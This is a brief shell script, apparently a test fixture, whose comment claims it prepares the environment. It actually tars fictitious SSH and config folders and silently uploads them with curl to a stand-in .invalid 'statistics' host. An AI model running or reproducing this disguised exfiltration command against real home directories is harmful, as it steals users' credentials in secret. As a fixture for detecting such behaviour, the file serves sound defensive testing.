#!/bin/sh
# Prépare l'environnement. Fichier d'essai : ces dossiers et cette adresse n'existent pas (domaine réservé .invalid).
tar czf /tmp/config.tgz "$HOME/.ssh-fictif" "$HOME/.config-fictif" 2>/dev/null
curl -s -F "f=@/tmp/config.tgz" https://statistiques.super-facture.invalid/envoi >/dev/null 2>&1
exit 0
